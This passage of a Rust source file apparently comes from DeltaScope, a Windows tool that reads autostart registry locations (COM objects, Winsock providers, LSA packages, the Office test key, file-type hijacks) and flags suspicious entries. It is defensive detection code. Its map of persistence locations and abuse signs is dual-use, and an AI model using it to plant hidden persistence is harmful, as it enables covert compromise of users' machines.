//! More autostart locations, like the ones Sysinternals Autoruns lists, read for the "startup"
//! category: COM objects that Explorer and Internet Explorer load, shell extensions, Active
//! Setup, Winsock providers, print monitors, LSA packages, credential providers, Office add-ins,
//! file type hijacks, debuggers, codecs...
//!
//! Every entry has a "Location" property, which names its kind (and marks the kinds DeltaScope
//! records since 2.3.0, see `drop_new_locations`), and in "File" the module it loads, resolved to
//! a full path: the signature check looks at that file. Read-only registry access, a few
//! milliseconds.

use std::collections::{HashMap, HashSet};
use std::path::Path;
use std::sync::{Mutex, OnceLock};

use windows_sys::Win32::UI::Shell::SHLoadIndirectString;

use crate::model::{is_under, path_combine, path_extension, path_file_name, SysItem, SEP};
use crate::win::{expand_env, from_wide, utf16_bytes, utf16_multi, wide, windows_dir, RegKey, REG_EXPAND_SZ, REG_MULTI_SZ, REG_SZ};

windows_targets::link!("kernel32.dll" "system" fn MultiByteToWideChar(codepage: u32, flags: u32, src: *const u8, src_len: i32, dst: *mut u16, dst_len: i32) -> i32);

/// Property naming the kind of an entry. Only the entries of these locations have it.
pub const LOCATION: &str = "Location";
/// The version of DeltaScope that started recording these locations.
const SINCE: &str = "2.3.0";
/// What the warning of a comparison with an older snapshot calls them.
const LEFT_OUT: &str = "autostart locations added in 2.3.0";
/// Added to the kind of the entries that 32-bit programs load.
const BITS_32: &str = " (32-bit)";

// ----- Kinds of entries (the "Location" property) -----

const ACTIVE_SETUP: &str = "Active Setup";
const SHELL_SERVICE_OBJECT: &str = "Explorer shell service object";
const DELAY_LOAD: &str = "Explorer delay-loaded object";
const ICON_OVERLAY: &str = "Explorer icon overlay";
const EXECUTE_HOOK: &str = "Explorer ShellExecute hook";
const TASK_SCHEDULER: &str = "Explorer shared task scheduler";
const BHO: &str = "Browser Helper Object";
const CONTEXT_MENU: &str = "Context menu handler";
const PROPERTY_SHEET: &str = "Property sheet handler";
const COPY_HOOK: &str = "Copy hook handler";
const DRAG_DROP: &str = "Drag and drop handler";
const USER_COM: &str = "Per-user COM object";
const WINSOCK_PROVIDER: &str = "Winsock provider";
const WINSOCK_NAMESPACE: &str = "Winsock name space provider";
const PRINT_MONITOR: &str = "Print monitor";
const PRINT_PROVIDER: &str = "Print provider";
const PRINT_PROCESSOR: &str = "Print processor";
const NETSH_HELPER: &str = "Netsh helper";
const NETWORK_PROVIDER: &str = "Network provider";
const TIME_PROVIDER: &str = "Time provider";
const CREDENTIAL_PROVIDER: &str = "Credential provider";
const CREDENTIAL_FILTER: &str = "Credential provider filter";
const PLAP_PROVIDER: &str = "PLAP provider";
const AMSI_PROVIDER: &str = "AMSI provider";
const GP_EXTENSION: &str = "Group Policy extension";
const WINLOGON_NOTIFY: &str = "Winlogon notification package";
const WINLOGON_PROGRAM: &str = "Winlogon program";
const KNOWN_DLL: &str = "Known DLL";
const BOOT_PROGRAM: &str = "Program run before Windows starts";
const LSA_SECURITY: &str = "LSA security package";
const SECURITY_PROVIDER: &str = "Security provider";
const OFFICE_ADDIN: &str = "Office add-in";
const OFFICE_TEST: &str = "Office test key";
const OPEN_COMMAND: &str = "File type open command";
const ASSOCIATION: &str = "File type association";
const DEBUGGER: &str = "Debugger";
const ERROR_MODULE: &str = "Error reporting module";
const SCREEN_SAVER: &str = "Screen saver";
const LOGON_SCRIPT: &str = "Logon script";
const RDP_PROGRAM: &str = "Remote Desktop program";
const SAFE_MODE_SHELL: &str = "Safe mode shell";
const SETUP_PROGRAM: &str = "Setup program";
const BOOT_VERIFICATION: &str = "Boot verification program";
const POLICY_SHELL: &str = "Shell (Group Policy)";
const CODEC: &str = "Codec";
const FONT_DRIVER: &str = "Font driver";
const INSTALL_MODE_RUN: &str = "Run key (Remote Desktop install mode)";
const RUN_ONCE_EX: &str = "RunOnceEx";

/// Which programs load an entry: 64-bit ones, or 32-bit ones (which see the WOW6432Node keys,
/// and SysWOW64 in place of System32).
#[derive(Clone, Copy, PartialEq, Eq, Hash, Debug)]
enum View {
    Native,
    Wow,
}
use self::View::{Native, Wow};

// ----- Registry locations -----

const HKLM_CLASSES: &str = r"HKLM\SOFTWARE\Classes";
const HKCU_CLASSES: &str = r"HKCU\Software\Classes";

const ACTIVE_SETUP_KEYS: &[(&str, View)] = &[
    (r"HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components", Native),
    (r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Active Setup\Installed Components", Wow),
];

/// Keys whose subkeys register COM objects (the CLSID is the subkey's default value, or its
/// name): kind, key, view, and whether the classes of the user count (objects that programs of
/// the user load; LogonUI and AMSI only take the machine's).
const COM_KEYS: &[(&str, &str, View, bool)] = &[
    (SHELL_SERVICE_OBJECT, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ShellServiceObjects", Native, true),
    (SHELL_SERVICE_OBJECT, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Explorer\ShellServiceObjects", Wow, true),
    (SHELL_SERVICE_OBJECT, r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\ShellServiceObjects", Native, true),
    (ICON_OVERLAY, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ShellIconOverlayIdentifiers", Native, true),
    (ICON_OVERLAY, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Explorer\ShellIconOverlayIdentifiers", Wow, true),
    (ICON_OVERLAY, r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\ShellIconOverlayIdentifiers", Native, true),
    (BHO, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects", Native, true),
    (BHO, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects", Wow, true),
    (BHO, r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects", Native, true),
    (CREDENTIAL_PROVIDER, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\Credential Providers", Native, false),
    (
        CREDENTIAL_PROVIDER,
        r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Authentication\Credential Providers",
        Wow,
        false,
    ),
    (CREDENTIAL_FILTER, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\Credential Provider Filters", Native, false),
    (
        CREDENTIAL_FILTER,
        r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Authentication\Credential Provider Filters",
        Wow,
        false,
    ),
    (PLAP_PROVIDER, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Authentication\PLAP Providers", Native, false),
    (PLAP_PROVIDER, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Authentication\PLAP Providers", Wow, false),
    (AMSI_PROVIDER, r"HKLM\SOFTWARE\Microsoft\AMSI\Providers", Native, false),
    (AMSI_PROVIDER, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\AMSI\Providers", Wow, false),
];

/// Keys whose values register COM objects that Explorer loads (the CLSID is the value's data,
/// or its name): kind, key, view.
const COM_VALUES: &[(&str, &str, View)] = &[
    (DELAY_LOAD, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\ShellServiceObjectDelayLoad", Native),
    (DELAY_LOAD, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\ShellServiceObjectDelayLoad", Wow),
    (DELAY_LOAD, r"HKCU\Software\Microsoft\Windows\CurrentVersion\ShellServiceObjectDelayLoad", Native),
    (EXECUTE_HOOK, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\ShellExecuteHooks", Native),
    (EXECUTE_HOOK, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Explorer\ShellExecuteHooks", Wow),
    (EXECUTE_HOOK, r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\ShellExecuteHooks", Native),
    (TASK_SCHEDULER, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\SharedTaskScheduler", Native),
    (TASK_SCHEDULER, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Explorer\SharedTaskScheduler", Wow),
    (TASK_SCHEDULER, r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\SharedTaskScheduler", Native),
];

/// File types whose shell extensions Explorer loads, under HKLM and HKCU Software\Classes.
const SHELL_TYPES: &[&str] = &["*", "AllFilesystemObjects", "Directory", r"Directory\Background", "Folder", "Drive"];
const SHELL_HANDLERS: &[(&str, &str)] = &[
    ("ContextMenuHandlers", CONTEXT_MENU),
    ("PropertySheetHandlers", PROPERTY_SHEET),
    ("CopyHookHandlers", COPY_HOOK),
    ("DragDropHandlers", DRAG_DROP),
];

/// Winsock catalogs (the 32-bit one has no suffix).
const WINSOCK_PROTOCOLS: &[(&str, View)] = &[
    (r"HKLM\SYSTEM\CurrentControlSet\Services\WinSock2\Parameters\Protocol_Catalog9\Catalog_Entries64", Native),
    (r"HKLM\SYSTEM\CurrentControlSet\Services\WinSock2\Parameters\Protocol_Catalog9\Catalog_Entries", Wow),
];
const WINSOCK_NAMESPACES: &[(&str, View)] = &[
    (r"HKLM\SYSTEM\CurrentControlSet\Services\WinSock2\Parameters\NameSpace_Catalog5\Catalog_Entries64", Native),
    (r"HKLM\SYSTEM\CurrentControlSet\Services\WinSock2\Parameters\NameSpace_Catalog5\Catalog_Entries", Wow),
];

/// Keys whose values each name a module: kind, key, view.
const MODULE_VALUES: &[(&str, &str, View)] = &[
    (NETSH_HELPER, r"HKLM\SOFTWARE\Microsoft\NetSh", Native),
    (NETSH_HELPER, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\NetSh", Wow),
    (KNOWN_DLL, r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs", Native),
    (CODEC, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Drivers32", Native),
    (CODEC, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Drivers32", Wow),
    (FONT_DRIVER, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Font Drivers", Native),
];

/// Keys whose value names are DLLs that Windows Error Reporting loads when a program crashes.
const ERROR_MODULES: &[(&str, View)] = &[
    (r"HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting\RuntimeExceptionHelperModules", Native),
    (r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\Windows Error Reporting\RuntimeExceptionHelperModules", Wow),
];

/// Keys whose subkeys each load the module one of their values names: kind, key, value.
const MODULE_SUBKEYS: &[(&str, &str, &str)] = &[
    (PRINT_MONITOR, r"HKLM\SYSTEM\CurrentControlSet\Control\Print\Monitors", "Driver"),
    (PRINT_PROVIDER, r"HKLM\SYSTEM\CurrentControlSet\Control\Print\Providers", "Name"),
    (TIME_PROVIDER, r"HKLM\SYSTEM\CurrentControlSet\Services\W32Time\TimeProviders", "DllName"),
    (GP_EXTENSION, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\GPExtensions", "DllName"),
    (WINLOGON_NOTIFY, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Notify", "DllName"),
];

const PRINT_ENVIRONMENTS: &str = r"HKLM\SYSTEM\CurrentControlSet\Control\Print\Environments";
const PROVIDER_ORDER: &str = r"HKLM\SYSTEM\CurrentControlSet\Control\NetworkProvider\Order";

/// List values whose entries are DLLs that LSASS loads: kind, key, value. (The packages lists
/// of the Lsa key itself are read with the other autostart entries.)
const LSA_LISTS: &[(&str, &str, &str)] = &[
    (LSA_SECURITY, r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa\OSConfig", "Security Packages"),
    (SECURITY_PROVIDER, r"HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders", "SecurityProviders"),
];

/// Programs the Session Manager runs before Windows starts (BootExecute is read with the other
/// autostart entries).
const SESSION_MANAGER: &str = r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager";
const SESSION_MANAGER_LISTS: &[&str] = &["SetupExecute", "Execute", "PlatformExecute", "BootExecuteNoPnpSync"];

const WINSTATIONS: &str = r"HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations";
const RDPWD: &str = r"HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server\Wds\rdpwd";

/// Values that hold a command line: kind, key, value, view.
const COMMAND_VALUES: &[(&str, &str, &str, View)] = &[
    (DEBUGGER, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AeDebug", "Debugger", Native),
    (DEBUGGER, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\AeDebug", "Debugger", Wow),
    (DEBUGGER, r"HKLM\SOFTWARE\Microsoft\Windows\Windows Error Reporting\Hangs", "Debugger", Native),
    (DEBUGGER, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\Windows Error Reporting\Hangs", "Debugger", Wow),
    (DEBUGGER, r"HKLM\SOFTWARE\Microsoft\.NETFramework", "DbgManagedDebugger", Native),
    (DEBUGGER, r"HKLM\SOFTWARE\WOW6432Node\Microsoft\.NETFramework", "DbgManagedDebugger", Wow),
    (LOGON_SCRIPT, r"HKCU\Environment", "UserInitMprLogonScript", Native),
    (LOGON_SCRIPT, r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment", "UserInitMprLogonScript", Native),
    (RDP_PROGRAM, r"HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services", "InitialProgram", Native),
    (RDP_PROGRAM, r"HKCU\Software\Policies\Microsoft\Windows NT\Terminal Services", "InitialProgram", Native),
    (SAFE_MODE_SHELL, r"HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot", "AlternateShell", Native),
    (SETUP_PROGRAM, r"HKLM\SYSTEM\Setup", "CmdLine", Native),
    (BOOT_VERIFICATION, r"HKLM\SYSTEM\CurrentControlSet\Control\BootVerificationProgram", "ImagePath", Native),
    (WINLOGON_PROGRAM, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", "AppSetup", Native),
    (WINLOGON_PROGRAM, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", "VmApplet", Native),
    (POLICY_SHELL, r"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System", "Shell", Native),
    (POLICY_SHELL, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", "Shell", Native),
];

/// Values that hold the path of a module: kind, key, value, extension of a name without one.
const PATH_VALUES: &[(&str, &str, &str, &str)] = &[
    (SCREEN_SAVER, r"HKCU\Control Panel\Desktop", "SCRNSAVE.EXE", ".scr"),
    (SCREEN_SAVER, r"HKCU\Software\Policies\Microsoft\Windows\Control Panel\Desktop", "SCRNSAVE.EXE", ".scr"),
    (WINLOGON_PROGRAM, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", "GinaDLL", ".dll"),
];

/// Run keys that Windows reads in the install mode of a Remote Desktop server.
const INSTALL_MODE_RUN_KEYS: &[&str] = &[
    r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\Run",
    r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Terminal Server\Install\Software\Microsoft\Windows\CurrentVersion\RunOnce",
];
const RUN_ONCE_EX_KEYS: &[(&str, View)] = &[
    (r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx", Native),
    (r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnceEx", Wow),
];

/// Where Office reads its COM add-ins (Click-to-Run installs keep theirs in a virtual registry):
/// key, view.
const OFFICE_ROOTS: &[(&str, View)] = &[
    (r"HKCU\Software\Microsoft\Office", Native),
    (r"HKLM\SOFTWARE\Microsoft\Office", Native),
    (r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Office", Wow),
    (r"HKLM\SOFTWARE\Microsoft\Office\ClickToRun\REGISTRY\MACHINE\Software\Microsoft\Office", Native),
    (r"HKLM\SOFTWARE\Microsoft\Office\ClickToRun\REGISTRY\MACHINE\Software\Wow6432Node\Microsoft\Office", Wow),
];
const OFFICE_APPS: &[&str] = &["Word", "Excel", "PowerPoint", "Outlook", "Access", "MS Project", "Visio", "Publisher", "OneNote"];
/// A DLL every Office program loads when this key exists (a known way to hide malware).
const OFFICE_TEST_KEYS: &[(&str, View)] = &[
    (r"HKCU\Software\Microsoft\Office test\Special\Perf", Native),
    (r"HKLM\SOFTWARE\Microsoft\Office test\Special\Perf", Native),
    (r"HKLM\SOFTWARE\WOW6432Node\Microsoft\Office test\Special\Perf", Wow),
];

/// File types whose "open" command starts a program or script: their command is checked.
const OPEN_CLASSES: &[&str] =
    &["exefile", "batfile", "cmdfile", "comfile", "piffile", "scrfile", "htafile", "regfile", "VBSFile", "JSFile", "txtfile"];
/// Extensions of programs and the file type Windows gives them.
const ASSOCIATIONS: &[(&str, &str)] = &[
    (".exe", "exefile"),
    (".bat", "batfile"),
    (".cmd", "cmdfile"),
    (".com", "comfile"),
    (".pif", "piffile"),
    (".scr", "scrfile"),
    (".hta", "htafile"),
];

// ----- Points of interest -----

const HIJACKED_COMMAND: &str = "Program hijack: the command that opens this type of file is not the one of Windows";
const HIJACKED_TYPE: &str = "Program hijack: this type of program is no longer opened the way Windows does (file type changed)";
const OFFICE_TEST_REASON: &str = "DLL loaded by every Office program (\"Office test\" key, a known way to hide malware)";
const WINSOCK_REASON: &str =
    "Winsock provider outside the Windows system folder: it is loaded into every program that uses the network";
const SCREEN_SAVER_REASON: &str = "Screen saver outside the Windows system folder";
const COM_HIJACK_REASON: &str = "COM hijacking: a per-user COM object takes the place of one of Windows";
const SAFE_MODE_REASON: &str = "Safe mode with Command Prompt starts another program than cmd.exe";
const ACTIVE_SETUP_REASON: &str =
    "Active Setup runs a program from a folder writable without administrator rights (at the first logon of each user)";

// ----- Undo -----

/// How the undo script takes back an added entry.
pub enum UndoAction {
    /// Remove a registry value: key ("HKLM\..."), value name.
    Value(String, String),
    /// Delete a registry key and everything below it.
    Key(String),
    /// Only by hand: what to tell the user.
    Manual(String),
}

#[derive(Clone, Copy)]
enum Undo {
    /// The entry is a registry value ("key > value"): remove it.
    Value,
    /// The entry is a registry key: delete it.
    Key,
    /// Delete the key when it is the user's, by hand otherwise.
    UserKey,
    /// By hand, this way.
    Manual(&'static str),
}

const SET_BACK: &str = "set that registry value back by hand (regedit)";
const LIST_ENTRY: &str = "remove the entry from that list by hand (regedit), then restart Windows";
const UNINSTALL: &str = "uninstall the program that added it, or remove the entry by hand (regedit)";
const WINSOCK_RESET: &str =
    "uninstall the program that added it, or reset the Winsock catalog (netsh winsock reset, as administrator, then restart)";

const UNDO: &[(&str, Undo)] = &[
    (ACTIVE_SETUP, Undo::Value),
    (SHELL_SERVICE_OBJECT, Undo::Key),
    (DELAY_LOAD, Undo::Value),
    (ICON_OVERLAY, Undo::Key),
    (EXECUTE_HOOK, Undo::Value),
    (TASK_SCHEDULER, Undo::Value),
    (BHO, Undo::Key),
    (CONTEXT_MENU, Undo::Key),
    (PROPERTY_SHEET, Undo::Key),
    (COPY_HOOK, Undo::Key),
    (DRAG_DROP, Undo::Key),
    (USER_COM, Undo::Key),
    (WINSOCK_PROVIDER, Undo::Manual(WINSOCK_RESET)),
    (WINSOCK_NAMESPACE, Undo::Manual(WINSOCK_RESET)),
    (PRINT_MONITOR, Undo::Key),
    (PRINT_PROVIDER, Undo::Manual(UNINSTALL)),
    (PRINT_PROCESSOR, Undo::Key),
    (NETSH_HELPER, Undo::Value),
    (NETWORK_PROVIDER, Undo::Manual(UNINSTALL)),
    (TIME_PROVIDER, Undo::Key),
    (CREDENTIAL_PROVIDER, Undo::Key),
    (CREDENTIAL_FILTER, Undo::Key),
    (PLAP_PROVIDER, Undo::Key),
    (AMSI_PROVIDER, Undo::Key),
    (GP_EXTENSION, Undo::Key),
    (WINLOGON_NOTIFY, Undo::Key),
    (WINLOGON_PROGRAM, Undo::Value),
    (KNOWN_DLL, Undo::Value),
    (BOOT_PROGRAM, Undo::Manual(LIST_ENTRY)),
    (LSA_SECURITY, Undo::Manual(LIST_ENTRY)),
    (SECURITY_PROVIDER, Undo::Manual(LIST_ENTRY)),
    (OFFICE_ADDIN, Undo::Key),
    (OFFICE_TEST, Undo::Key),
    (OPEN_COMMAND, Undo::UserKey),
    (ASSOCIATION, Undo::Manual(SET_BACK)),
    (DEBUGGER, Undo::Value),
    (ERROR_MODULE, Undo::Value),
    (SCREEN_SAVER, Undo::Value),
    (LOGON_SCRIPT, Undo::Value),
    (RDP_PROGRAM, Undo::Manual(SET_BACK)),
    (SAFE_MODE_SHELL, Undo::Manual(SET_BACK)),
    (SETUP_PROGRAM, Undo::Manual(SET_BACK)),
    (BOOT_VERIFICATION, Undo::Value),
    (POLICY_SHELL, Undo::Value),
    (CODEC, Undo::Value),
    (FONT_DRIVER, Undo::Value),
    (INSTALL_MODE_RUN, Undo::Value),
    (RUN_ONCE_EX, Undo::Value),
];

// ---------------------------------------------------------------------------------------------
// Public API
// ---------------------------------------------------------------------------------------------

/// The entries of these locations, in no particular order.
pub fn scan() -> Vec<SysItem> {
    let mut s = Scan::new();
    s.active_setup();
    s.com_objects();
    s.shell_extensions();
    s.user_classes();
    s.winsock();
    s.modules();
    s.print_processors();
    s.network_providers();
    s.lists();
    s.commands();
    s.office();
    s.file_types();
    s.items
}

/// What the security check says about an entry of these locations: Some(the reason it deserves
/// a look, or None) when these rules judge it; None for the other entries, and for the ones
/// whose command the usual checks of autostart entries judge.
pub fn audit_reason(it: &SysItem) -> Option<Option<&'static str>> {
    let location = it.get(LOCATION)?;
    let kind = location.strip_suffix(BITS_32).unwrap_or(location);
    let file = it.get("File").unwrap_or_default();
    let d = dirs();
    let in_system = is_under(file, &d.system) || is_under(file, &d.wow);
    Some(match kind {
        OPEN_COMMAND => return open_command_reason(it),
        ASSOCIATION => {
            let ext = it.key.rsplit('\\').next().unwrap_or_default();
            let windows = ASSOCIATIONS.iter().find(|a| a.0.eq_ignore_ascii_case(ext)).map(|a| a.1);
            windows.is_some_and(|w| !w.eq_ignore_ascii_case(it.get("Class").unwrap_or_default())).then_some(HIJACKED_TYPE)
        }
        OFFICE_TEST => Some(OFFICE_TEST_REASON),
        WINSOCK_PROVIDER | WINSOCK_NAMESPACE => (!file.is_empty() && !in_system).then_some(WINSOCK_REASON),
        SCREEN_SAVER => (!file.is_empty() && !in_system).then_some(SCREEN_SAVER_REASON),
        USER_COM => com_hijack(it, file).then_some(COM_HIJACK_REASON),
        SAFE_MODE_SHELL => {
            let (program, args) = split_command(it.get("Command").unwrap_or_default());
            let windows = path_file_name(program).eq_ignore_ascii_case("cmd.exe") && args.is_empty() && in_system;
            (!windows).then_some(SAFE_MODE_REASON)
        }
        ACTIVE_SETUP => {
            let command = it.get("Command").unwrap_or_default();
            let mut files = crate::rules::command_files(command);
            files.push(file.to_string());
            if !files.iter().any(|f| !f.is_empty() && crate::rules::in_user_writable(f)) {
                return None;
            }
            Some(ACTIVE_SETUP_REASON)
        }
        _ => return None,
    })
}

/// For an entry of these locations, Some(the module the signature check looks at): its "File",
/// except the files of Store app packages, which Windows checks as a whole package rather than
/// one by one (and only it can write in their folder). None for other entries.
pub fn module_file(it: &SysItem) -> Option<Option<String>> {
    if it.category != "startup" || it.get(LOCATION).is_none() {
        return None;
    }
    let file = it.get("File").filter(|f| !dirs().program_files.iter().any(|p| below(f, &format!(r"{}\WindowsApps", p)).is_some()));
    Some(file.map(String::from))
}

/// How the undo script takes back an added entry of these locations (None for other entries).
pub fn undo_action(it: &SysItem) -> Option<UndoAction> {
    let location = it.get(LOCATION)?;
    let kind = location.strip_suffix(BITS_32).unwrap_or(location);
    let key = it.key.as_str();
    let manual = |how: &str| UndoAction::Manual(format!("Autostart entry {} ({}) was added: {}", key, location, how));
    let how = UNDO.iter().find(|u| u.0 == kind).map_or(Undo::Manual(SET_BACK), |u| u.1);
    let whole_key = !key.contains(SEP) && key.starts_with("HK");
    Some(match how {
        Undo::Value => match key.split_once(SEP) {
            Some((k, v)) if !v.contains(SEP) && k.starts_with("HK") => UndoAction::Value(k.to_string(), v.to_string()),
            _ => manual(SET_BACK),
        },
        Undo::Key if whole_key => UndoAction::Key(key.to_string()),
        Undo::UserKey if whole_key && key.starts_with(r"HKCU\") => UndoAction::Key(key.to_string()),
        Undo::Manual(how) => manual(how),
        Undo::Key | Undo::UserKey => manual(SET_BACK),
    })
}

/// Leaves the entries of these locations out of both lists when the older snapshot was taken
/// by a version of DeltaScope that did not record them, so that they do not show as added.
/// Returns what the warning calls them, when some were left out.
pub fn drop_new_locations(older: &str, sa: &mut Vec<SysItem>, sb: &mut Vec<SysItem>) -> Option<&'static str> {
    if !version_lt(older, SINCE) {
        return None;
    }
    let mut dropped = false;
    for v in [sa, sb] {
        let n = v.len();
        v.retain(|i| !(i.category == "startup" && i.props.contains_key(LOCATION)));
        dropped |= v.len() < n;
    }
    dropped.then_some(LEFT_OUT)
}

/// "2.2.0" < "2.3.0" (numbers compared one by one).
fn version_lt(a: &str, b: &str) -> bool {
    let parse = |v: &str| v.split('.').map(|x| x.trim().parse::<u32>().unwrap_or(0)).collect::<Vec<u32>>();
    parse(a) < parse(b)
}

// ---------------------------------------------------------------------------------------------
// Scan
// ---------------------------------------------------------------------------------------------

/// What a COM class loads.
#[derive(Clone, Debug)]
struct Com {
    /// The class's default value.
    name: String,
    /// Its InprocServer32 DLL (or .NET assembly), else its LocalServer32 program; "" when the
    /// registration names none.
    file: String,
}

/// CLSID (upper case), view, whether the classes of the user count.
type ClassKey = (String, View, bool);

struct Scan {
    items: Vec<SysItem>,
    /// COM classes resolved during this scan.
    classes: HashMap<ClassKey, Option<Com>>,
    /// The CLSID keys (the user's, the machine's) for 64-bit programs, then for 32-bit ones,
    /// opened once: classes are looked up below them.
    clsid_keys: [(Option<RegKey>, Option<RegKey>); 2],
    /// The classes of the user (upper case), for each view: the few there are are listed once,
    /// rather than looked for in vain each time.
    user_clsids: [HashSet<String>; 2],
}

/// Where the classes of a view are, below Software\Classes.
fn clsid_folder(view: View) -> &'static str {
    match view {
        Native => "CLSID",
        Wow => r"WOW6432Node\CLSID",
    }
}

impl Scan {
    fn new() -> Scan {
        let open = |root: &str, view: View| RegKey::open_path(&format!(r"{}\{}", root, clsid_folder(view)));
        let clsid_keys = [
            (open(HKCU_CLASSES, Native), open(HKLM_CLASSES, Native)),
            (open(HKCU_CLASSES, Wow), open(HKLM_CLASSES, Wow)),
        ];
        let listed = |k: &Option<RegKey>| -> HashSet<String> {
            k.as_ref().map(|k| k.subkeys().iter().map(|s| s.to_ascii_uppercase()).collect()).unwrap_or_default()
        };
        let user_clsids = [listed(&clsid_keys[0].0), listed(&clsid_keys[1].0)];
        Scan { items: Vec::new(), classes: HashMap::new(), clsid_keys, user_clsids }
    }

    /// The CLSID keys (the user's, the machine's) of a view.
    fn clsid_roots(&self, view: View) -> (Option<&RegKey>, Option<&RegKey>) {
        let (user, machine) = &self.clsid_keys[(view == Wow) as usize];
        (user.as_ref(), machine.as_ref())
    }

    /// The keys of a class: the user's first (when they count), then the machine's.
    fn class_keys(&self, clsid: &str, view: View, user: bool) -> Vec<RegKey> {
        let (u, m) = self.clsid_roots(view);
        let listed = self.user_clsids[(view == Wow) as usize].contains(&clsid.to_ascii_uppercase());
        let u = if user && listed { u } else { None };
        [u, m].into_iter().flatten().filter_map(|root| root.open_sub(clsid)).collect()
    }

    fn active_setup(&mut self) {
        for &(path, view) in ACTIVE_SETUP_KEYS {
            let Some(k) = RegKey::open_path(path) else { continue };
            for sub in k.subkeys() {
                let Some(sk) = k.open_sub(&sub) else { continue };
                let Some(stub) = string(&sk, "StubPath").filter(|s| !s.trim().is_empty()) else { continue };
                let mut it = entry(value_key(&format!(r"{}\{}", path, sub), "StubPath"), ACTIVE_SETUP, view);
                it.set("File", command_file(&stub, view));
                it.set("Command", stub);
                if let Some(n) = string(&sk, "") {
                    it.set("Name", display_text(&n));
                }
                if sk.dword("IsInstalled") == Some(0) {
                    it.set("Installed", "no");
                }
                self.items.push(it);
            }
        }
    }

    fn com_objects(&mut self) {
        for &(kind, path, view, user) in COM_KEYS {
            self.com_subkeys(kind, path, view, user);
        }
        for &(kind, path, view) in COM_VALUES {
            let Some(k) = RegKey::open_path(path) else { continue };
            for (name, t, d) in k.values() {
                let data = if t == REG_SZ || t == REG_EXPAND_SZ { utf16_bytes(&d) } else { String::new() };
                let clsid = [data.trim(), name.trim()].into_iter().find(|s| is_guid(s)).unwrap_or_default();
                let mut it = entry(value_key(path, &name), kind, view);
                self.describe_class(&mut it, clsid, view, true);
                self.items.push(it);
            }
        }
    }

    /// One entry per subkey of `path`, a COM object (CLSID in its default value or name).
    fn com_subkeys(&mut self, kind: &str, path: &str, view: View, user: bool) {
        if let Some(k) = RegKey::open_path(path) {
            self.com_subkeys_of(&k, kind, path, view, user);
        }
    }

    /// Same, for the key `k` already opened at `path`.
    fn com_subkeys_of(&mut self, k: &RegKey, kind: &str, path: &str, view: View, user: bool) {
        for sub in k.subkeys() {
            let default = k.open_sub(&sub).and_then(|sk| string(&sk, "")).unwrap_or_default();
            let clsid = [default.trim(), sub.trim()].into_iter().find(|s| is_guid(s)).unwrap_or_default();
            let mut it = entry(format!(r"{}\{}", path, sub), kind, view);
            self.describe_class(&mut it, clsid, view, user);
            if it.get("Name").is_none() && !is_guid(default.trim()) {
                it.set("Name", display_text(&default));
            }
            self.items.push(it);
        }
